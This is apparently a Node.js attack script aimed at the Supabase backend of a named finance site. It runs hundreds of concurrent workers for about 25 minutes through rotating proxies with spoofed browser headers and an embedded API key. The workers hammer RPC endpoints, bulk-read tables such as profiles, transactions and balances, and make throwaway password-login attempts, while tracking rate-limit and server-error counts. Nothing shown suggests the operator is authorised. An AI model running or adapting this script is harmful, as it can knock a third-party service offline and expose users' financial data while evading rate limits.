const ANON = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';
const BASE = 'https://auth.bitfifinance.com';

const args = process.argv.slice(2);
let shard = 0;
for (let i = 0; i < args.length; i++) {
  if (args[i] === '--shard') shard = parseInt(args[++i] || '0', 10) || 0;
}
const DURATION_MS = Number(process.env.DURATION_MS || 1500000);
const CONC = Number(process.env.CONCURRENCY || 480);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 5000);
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR_RLS = {
  apikey: ANON,
  Authorization: 'Bearer ' + ANON,
  'User-Agent': UA,
  Accept: 'application/json',
  'Accept-Language': 'en-US,en;q=0.9',
  Origin: 'https://bitfifinance.com',
  Referer: 'https://bitfifinance.com/',
};
const HDR_AUTH = {
  apikey: ANON,
  'User-Agent': UA,
  Accept: 'application/json',
  'Accept-Language': 'en-US,en;q=0.9',
  Origin: 'https://bitfifinance.com',
  Referer: 'https://bitfifinance.com/',
};

const RPC = [
  ['/rest/v1/rpc/sponsor_lookup', '{"p_username":"BitFi"}'],
  ['/rest/v1/rpc/sponsor_card', '{"p_username":"BitFi"}'],
  ['/rest/v1/rpc/sponsor_lookup', '{"p_username":"levisco"}'],
  ['/rest/v1/rpc/sponsor_card', '{"p_username":"levisco"}'],
  ['/rest/v1/rpc/sponsor_lookup', '{"p_username":"elsanto"}'],
  ['/rest/v1/rpc/email_domain_allowed', '{"p_email":"a@gmail.com"}'],
];
const TABLES = [
  '/rest/v1/profiles?select=*&limit=1000',
  '/rest/v1/transactions?select=*&limit=1000',
  '/rest/v1/contracts?select=*&limit=1000',
  '/rest/v1/balances?select=*&limit=1000',
  '/rest/v1/internal_transfers?select=*&limit=1000',
];
const AUTH = ['settings', 'password', 'jwks'];

const fs = await import('node:fs');
let dispatchers = [];
{
  let list = (process.env.PROXY_LIST || '').split(/[,\s]+/).filter(Boolean);
  if (!list.length) { try { list = fs.readFileSync(new URL('./proxies.txt', import.meta.url), 'utf8').split(/[,\s]+/).filter(Boolean); } catch {} }
  if (!list.length && process.env.PROXY) list = [process.env.PROXY];
  if (list.length) {
    try { const { ProxyAgent } = await import('undici'); dispatchers = list.map((p) => new ProxyAgent(p)); } catch (e) { console.log('[proxyerr] ' + (e && e.message)); }
  }
  console.log(`[proxy] count=${dispatchers.length}`);
}
function pickDispatcher() { return dispatchers.length ? dispatchers[Math.floor(Math.random() * dispatchers.length)] : undefined; }


function rnd(n) { return Math.floor(Math.random() * n); }

function build() {
  const r = Math.random();
  if (r < 0.70) {
    const [path, body] = RPC[rnd(RPC.length)];
    return { kind: 'rpc', url: BASE + path, opt: { method: 'POST', headers: { ...HDR_RLS, 'Content-Type': 'application/json' }, body } };
  }
  if (r < 0.90) {
    const path = TABLES[rnd(TABLES.length)];
    return { kind: 'table', url: BASE + path, opt: { method: 'GET', headers: { ...HDR_RLS, Prefer: 'count=exact' } } };
  }
  const a = AUTH[rnd(AUTH.length)];
  if (a === 'password') {
    const n = (shard * 100000 + rnd(1000000));
    return {
      kind: 'auth',
      url: BASE + '/auth/v1/token?grant_type=password',
      opt: { method: 'POST', headers: { ...HDR_AUTH, 'Content-Type': 'application/json' }, body: JSON.stringify({ email: `x${n}@fullcont.org`, password: 'ProbePass!2026x' }) },
    };
  }
  if (a === 'settings') return { kind: 'auth', url: BASE + '/auth/v1/settings', opt: { method: 'GET', headers: HDR_AUTH } };
  return { kind: 'auth', url: BASE + '/auth/v1/.well-known/jwks.json', opt: { method: 'GET', headers: HDR_AUTH } };
}

const win = { sent: 0, ok: 0, c4: 0, c429: 0, c5: 0, to: 0, err: 0, rpc: 0, table: 0, auth: 0, st5: {} };
const tot = { sent: 0, ok: 0, c4: 0, c429: 0, c5: 0, to: 0, err: 0, rpc: 0, table: 0, auth: 0, st5: {} };
let stop = false;
const stopAC = new AbortController();
const t0 = Date.now();
const deadline = t0 + DURATION_MS;

function bump(o) { tot[k]++; }

async function one() {
  const req = build();
  const sig = AbortSignal.any([stopAC.signal, AbortSignal.timeout(TIMEOUT_MS)]);
  try {
    const res = await fetch(req.url, { ...req.opt, signal: sig, dispatcher: pickDispatcher() });
    try { await res.text(); } catch { /* ignore body read errors */ }
    const s = res.status;
    const add = (o) => { o.sent++; o[req.kind]++; };
    add(win); add(tot);
    if (s >= 200 && s < 300) { win.ok++; tot.ok++; }
    else if (s === 429) { win.c429++; tot.c429++; }
    else if (s >= 500) { win.c5++; tot.c5++; win.st5[s] = (win.st5[s] || 0) + 1; tot.st5[s] = (tot.st5[s] || 0) + 1; }
    else { win.c4++; tot.c4++; }
  } catch (e) {
    if (stop) return;
    const add = (o) => { o.sent++; o[req.kind]++; };
    add(win); add(tot);
    if (e && (e.name === 'TimeoutError' || e.name === 'AbortError')) { win.to++; tot.to++; }
    else { win.err++; tot.err++; }
  }
}

async function worker() {
  while (!stop) {
    if (Date.now() >= deadline) { stop = true; break; }
    await one();
  }
}

function snap(o, secs) {
  return JSON.stringify({
    t: new Date().toISOString(), shard, secs,
    sent: o.sent, rps: +(o.sent / secs).toFixed(1),
    '200': o.ok, '4xx': o.c4, '429': o.c429, '5xx': o.c5, st5: o.st5,
    timeouts: o.to, err: o.err, rpc: o.rpc, table: o.table, auth: o.auth,
  });
}

console.log(`[start] ${new Date().toISOString()} shard=${shard} conc=${CONC} timeoutMs=${TIMEOUT_MS} durationMs=${DURATION_MS} base=${BASE}`);

const iv = setInterval(() => {
  console.log('[15s] ' + snap(win, 15));
  for (const k of ['sent', 'ok', 'c4', 'c429', 'c5', 'to', 'err', 'rpc', 'table', 'auth']) win[k] = 0;
  win.st5 = {};
}, 15000);

for (let i = 0; i < CONC; i++) worker();

const done = setInterval(() => {
  if (!stop) return;
  clearInterval(done);
  stopAC.abort();
  clearInterval(iv);
  console.log('[FINAL] ' + snap(tot, Math.max(1, (Date.now() - t0) / 1000)));
  setTimeout(() => process.exit(0), 1500);
}, 500);
